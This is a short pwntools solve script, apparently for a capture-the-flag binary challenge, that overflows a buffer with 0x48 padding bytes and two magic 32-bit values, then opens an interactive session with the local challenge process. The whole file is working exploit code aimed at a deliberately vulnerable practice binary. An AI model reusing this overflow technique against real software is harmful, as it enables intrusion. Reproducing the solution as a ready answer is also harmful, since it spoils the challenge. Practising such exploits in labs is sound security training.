#!/usr/bin/env python3

from pwn import *

BINARY = './dist/chall'
HOST = 'localhost'#'chall.agrihack.my.id'
PORT = 31946

elf = context.binary = ELF(BINARY)

# p = connect(HOST, PORT)
p = process(BINARY)

payload = flat(
    b'A'*0x48,
    p32(0x600ddeed),
    p32(0xb1e55ed)
)

p.recvuntil(b'? ')
p.sendline(payload)

p.interactive()
